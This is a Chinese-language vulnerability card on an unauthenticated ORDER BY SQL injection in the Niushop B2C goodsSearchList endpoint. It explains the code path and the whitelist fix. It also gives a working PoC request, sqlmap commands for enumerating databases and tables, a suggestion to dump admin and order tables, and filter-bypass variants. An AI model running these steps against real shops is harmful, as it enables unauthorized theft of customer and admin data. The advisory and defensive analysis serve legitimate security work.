---
id: web-generic-sqli-niushop-goodssearchlist-order-sort-concat
title: Niushop B2C 商城 goodsSearchList 的 order/sort 参数拼接进 ORDER BY：前台未授权排序注入，sqlmap 直取库表
type: scenario
domain: web
path: web/generic/sqli
technique: niushop-goods-search-order-sort-orderby-injection
tags:
- php
- thinkphp
- sqli
- order-by
- injection
- cms
- ecommerce
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1243
  verified_at: '2026-12-14T11:01:52+08:00'
  notes: 已对照原文核对：Goods.php goodsSearchList 取 POST order/sort 拼 $orderby、经 service→view model→BaseModel::viewPageQuery 的 ->order($order)->select() 透传，图01-08 与原文一致；前台 AJAX 未授权，order=* 供 sqlmap 标记，图10-12 实测取到 niushop_b2c 库表；修复图13 为 in_array 白名单。原文未写受影响版本，未设 versions；无 CVE。与库中其他 Niushop 端点卡（getGoodsListByConditions、promotionzone）sink 不同，非同链。
url: /docs/web/generic/sqli/web-generic-sqli-niushop-goodssearchlist-order-sort-concat/
draft: false
kb_aliases:
- Niushop 排序注入
- goodsSearchList order 注入
- ThinkPHP order by 字符串拼接注入
- 商城商品搜索排序 SQL 注入
---

## 一句话结论

Niushop B2C 商城（ThinkPHP 5.0）前台商品搜索接口 `/wap/Goods/goodsSearchList` 把 POST 的 `order`、`sort` 参数直接拼成 `$orderby = $order . ' ' . $sort`，沿 Goods 服务 → 视图模型 → `BaseModel::viewPageQuery` 一路透传，最终以 `->order($order)->select()` 原样进入 SQL 的 ORDER BY 位置且无白名单；攻击者提交 `order=*`（sqlmap 标记）即可完成排序注入，枚举当前库与全部表。

## 原理

- **入口拼接**：`Application/wap/Controller/Goods.php` 的 `goodsSearchList()` 从 POST 取 `order`、`sort`，当 `order` 非空时执行 `$orderby = $order . ' ' . $sort;`，随后把 `$orderby` 传给商品服务的 `getGoodsList()`。
- **多层透传**：`data/service/Goods.php::getGoodsList()` → `data/model/NsGoodsViewModel.php::getGoodsViewList()` → `getGoodsViewQuery()` → 基类 `data/model/BaseModel.php::viewPageQuery($viewObj, $page_index, $page_size, $condition, $order)`，最后 `$viewObj->where($condition)->order($order)->select()`。
- **sink 为什么危险**：ThinkPHP 5 的 `Query::order()` 接受字符串时把内容作为排序表达式拼进 SQL 的 `ORDER BY` 后段；排序字段/方向属于 SQL 语法结构，无法用参数绑定占位，只能白名单枚举。代码直接拼接用户字符串，等于让攻击者控制 SQL 语法片段。
- **可利用形态**：注入点在 ORDER BY 表达式处，可用 sqlmap 的 `*` 标记参数位置，支持布尔/时间盲注与报错注入；本链无需登录（AJAX 前台接口），默认参数 `order=*&sort=asc` 即触发。
- **成立边界**：入口要求 `X-Requested-With: XMLHttpRequest`（`request()->isAjax()` 判断）且 `order` 非空；数据库为 MySQL 时按文章 sqlmap 流程可直接枚举库表。

## 触发条件

- 目标为 Niushop B2C（ThinkPHP 5.0 内核）且 `/index.php?s=/wap/Goods/goodsSearchList` 可匿名访问。
- 请求带 `X-Requested-With: XMLHttpRequest` 且 `order` 非空，进入 `$orderby` 拼接分支。
- `order`/`sort` 未做枚举白名单（文章修复前的默认行为）。

## 利用步骤

1. 抓取商品搜索请求或直接构造 POST：`/index.php?s=/wap/Goods/goodsSearchList`，body 为 `sear_name=&sear_type=1&order=*&sort=asc&controlType=&shop_id=0&page=1`，带 `X-Requested-With: XMLHttpRequest`。
2. 保存为 `niushop.txt`，执行 `sqlmap -r niushop.txt --random-agent --batch --dbms "mysql"` 确认注入点。
3. `sqlmap -r niushop.txt --random-agent --batch --dbms "mysql" --current-db` 取当前库（文章环境为 `niushop_b2c`）。
4. `sqlmap -r niushop.txt --random-agent --batch --dbms "mysql" -D niushop_b2c --tables` 枚举表。
5. 按目标继续 dump 管理员/订单等表，或改用报错/时间盲注手工验证。

## PoC

```http
POST /index.php?s=/wap/Goods/goodsSearchList HTTP/1.1
Host: target
X-Requested-With: XMLHttpRequest
Content-Type: application/x-www-form-urlencoded

sear_name=&sear_type=1&order=*&sort=asc&controlType=&shop_id=0&page=1
```

```bash
sqlmap -r niushop.txt --random-agent --batch --dbms "mysql" --current-db
sqlmap -r niushop.txt --random-agent --batch --dbms "mysql" -D niushop_b2c --tables
```

文章实测 sqlmap 识别出 ORDER BY 注入（`ORDER BY` 后拼接可控），取到库名 `niushop_b2c` 并列出数据表。

## 变体与关联

- 同类排序注入：`[[web-generic-sqli-bootdo-sort-order-token]]`（`${sort} ${order}` 文本拼接）、`[[web-generic-sqli-filepress-order-orderby-time-blind]]`、`[[web-generic-sqli-fastcms-article-list-orderby-injection]]`、`[[web-generic-sqli-mcms-formdata-querydata-orderby]]` 等，均为列表接口排序参数进入 ORDER BY。
- 框架层变体：`[[web-generic-sqli-thinkphp5-order-array-key-field-injection]]`（CVE-2018-16385，order 数组 key 进 field() 拼接）是 TP5 自身的入口，本卡是业务代码把字符串传给 `order()`。
- 变体：若 `order` 被过滤，可尝试 `sort` 单独注入、大小写/注释/空白混淆，或改用 `updatexml`/`extractvalue` 报错回显；时间盲注可用 `if(sleep(n),1,1)` 形态。

## 检测与防御

- 排序字段必须白名单映射：文章修复即用 `in_array($order, ["ng.sort","column1"])`、`in_array($sort, ["asc","desc"])` 校验，不在白名单则回退默认值；更稳妥的是数组映射字段名，绝不拼接原始字符串。
- ORDER BY 等语法位置无法参数绑定，禁止把用户输入直接拼入；对全站列表接口统一排序参数校验组件。
- WAF/日志检测：`order`/`sort` 参数中出现 `*`、逗号、括号、`case`、`if(`、`sleep(`、`updatexml` 等特征；sqlmap 默认 UA/随机 UA 对 `goodsSearchList` 的高频请求。
- 代码审计：搜索 `->order(`、`orderBy`、`ORDER BY` 拼接点，向上追踪参数来源是否为请求输入。
